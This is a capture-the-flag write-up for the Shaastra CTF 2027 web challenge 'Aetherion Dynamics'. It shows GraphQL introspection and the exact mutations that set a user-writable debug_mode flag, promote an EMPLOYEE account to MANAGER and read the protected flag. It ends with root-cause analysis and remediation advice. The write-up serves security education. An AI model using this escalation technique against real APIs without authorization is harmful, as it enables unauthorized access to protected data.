# Aetherion Dynamics — Shaastra CTF 2027

**Category:** Web  
**Challenge:** Aetherion Dynamics  
**Team:** PULSE PROTOCOL  
**Participant:** Sangeeth Marisamy  
**Target:** `http://34.100.195.217:8083`

## 1. Executive Summary

The challenge involved an internal GraphQL API exposed by a fictional company's website. The application initially assigned the user the `EMPLOYEE` role, while the flag was accessible only to managers.

The vulnerability was caused by an insecure metadata update mechanism that allowed users to enable `debug_mode`. The promotion mutation incorrectly treated Debug Mode as an alternative to manager authorization.

By enabling Debug Mode and invoking the promotion mutation, I obtained the `MANAGER` role and accessed the protected company secret.

## 2. Initial Reconnaissance

The root path served a static HTML marketing page with no visible forms, meaningful JavaScript functionality, or useful navigation links.

Response headers revealed:

- `Werkzeug/2.2.3`
- A Flask session cookie

These indicated that the application was likely running on a Python Flask backend.

I checked common paths such as:

```text
/api
/admin
/login
/dashboard
/robots.txt
```

These returned the default Flask 404 response.

A brief directory sweep did not reveal useful endpoints. After the server began rate-limiting or timing out, I stopped the scan and moved to the challenge's internal API clue.

## 3. GraphQL API Discovery

The `/graphql` endpoint responded with a GraphQL-specific error instead of a 404:

```http
HTTP 200
```

```json
{
  "errors": [
    {
      "message": "Must provide query string."
    }
  ]
}
```

This confirmed that a GraphQL endpoint was available.

Schema introspection revealed the following operations.

### Queries

| Query | Description / Observation |
|---|---|
| `me` | Returns current user information |
| `companySecret` | Reads the flag; requires MANAGER role |
| `debugSqlQuery` | Debug SQL functionality |
| `internalLogViewer` | Internal log viewer |
| `adminPanelConfig` | Administrative configuration |
| `serverTime` | Server time |
| `listActiveSessions` | Active sessions |
| `systemVersion` | Application version |

### Mutations

| Mutation | Purpose |
|---|---|
| `updateMetadata(metadataJson: String!)` | Updates user metadata |
| `promoteToManager` | Attempts role promotion |
| `resetPassword(email: String)` | Password reset |
| `uploadAvatar(filename, imageData)` | Avatar upload |
| `legacyLogin(username, password)` | Legacy authentication |

## 4. Identifying the Initial User State

I queried the `me` operation:

```graphql
{
  me
}
```

The response showed:

```json
{
  "data": {
    "me": "User: guest_employee | Role: EMPLOYEE | Metadata: {\"theme\": \"light\", \"notifications\": true}"
  }
}
```

The starting account had the `EMPLOYEE` role, meaning the manager-only secret was not directly accessible.

## 5. Investigating the Exposed Operations

I tested the suspicious operations to understand their behavior.

| Operation | Response | Observation |
|---|---|---|
| `debugSqlQuery` | SQL Execution disabled by policy #9021 | Disabled functionality |
| `legacyLogin` | Legacy Login Deprecated | Deprecated endpoint |
| `internalLogViewer` | Generic health-check logs | No useful information |
| `adminPanelConfig` | 403 Forbidden: Invalid Token | Required an unavailable token |
| `promoteToManager` | Unauthorized: You must be a Manager or in Debug Mode | Important authorization clue |

The `promoteToManager` response revealed an important detail: authorization accepted either the `MANAGER` role or Debug Mode.

This made the metadata update operation worth investigating.

## 6. Exploitation — Enabling Debug Mode

First, I attempted to update the role directly using:

```json
{
  "role": "MANAGER"
}
```

The application rejected the key and returned the allowed metadata keys:

```text
Invalid Config Key: 'role'.
Allowed keys are: ['theme', 'notifications', 'debug_mode']
```

This revealed that `debug_mode` was an accepted metadata setting.

I then used the `updateMetadata` mutation to enable it:

```http
POST /graphql
Content-Type: application/json
```

```json
{
  "query": "mutation($m:String!){ updateMetadata(metadataJson:$m){ ok } }",
  "variables": {
    "m": "{\"debug_mode\": true}"
  }
}
```

The server confirmed the update:

```json
{
  "data": {
    "updateMetadata": {
      "ok": true
    }
  }
}
```

I verified the updated state with another `me` query:

```graphql
{
  me
}
```

The response showed:

```json
{
  "data": {
    "me": "User: guest_employee | Role: EMPLOYEE | Metadata: {\"debug_mode\": true}"
  }
}
```

Debug Mode was now enabled while the account still had the `EMPLOYEE` role.

## 7. Privilege Escalation

With Debug Mode active, I invoked the promotion mutation:

```graphql
mutation {
  promoteToManager {
    newRole
  }
}
```

The server returned:

```json
{
  "data": {
    "promoteToManager": {
      "newRole": "MANAGER"
    }
  }
}
```

The account had successfully transitioned from `EMPLOYEE` to `MANAGER`.

## 8. Retrieving the Flag

Finally, I queried both the current user and the protected company secret:

```graphql
{
  me
  companySecret
}
```

The response was:

```json
{
  "data": {
    "me": "User: guest_employee | Role: MANAGER | Metadata: {\"debug_mode\": true}",
    "companySecret": "Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}"
  }
}
```

The protected secret was successfully retrieved.

## 9. Root Cause Analysis

Two security weaknesses combined to create the privilege-escalation vulnerability.

### 9.1 User-Controlled Debug Mode

The application allowed users to modify `debug_mode` through the metadata update functionality.

A development-only setting was exposed as a user-controlled production setting.

### 9.2 Debug Mode Bypassed Role Authorization

The `promoteToManager` authorization logic accepted Debug Mode as an alternative to the `MANAGER` role.

Consequently, an ordinary employee could enable Debug Mode and satisfy the promotion check.

### Recommended Remediation

1. Remove `debug_mode` from user-editable metadata.
2. Ensure debug functionality is disabled in production.
3. Require explicit server-side authorization for role changes.
4. Never treat a user-controlled configuration value as proof of administrative privilege.
5. Add authorization tests for privilege-escalation paths.

## 10. Final Flag

```text
Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}
```

## 11. Key Takeaways

- GraphQL error responses can reveal hidden API endpoints.
- Schema introspection helps identify exposed queries and mutations.
- Error messages can disclose accepted configuration keys and authorization conditions.
- User-controlled debug settings should never influence privileged authorization decisions.
- Role changes must be enforced using trusted server-side authorization checks.

**Conclusion:** The challenge was solved by discovering the GraphQL API, identifying the writable `debug_mode` metadata setting, and tracing how it bypassed the manager authorization check.

## AI Usage Disclosure

- **AI Tool:** ChatGPT
- **Usage:** Challenge analysis, GraphQL explanations, debugging, and writeup preparation.
- **Method:** Chat-based AI assistance only.
- **Agentic AI:** Not used.

**ChatGPT Share Link:** ADD THIS CHALLENGE'S SHARE LINK
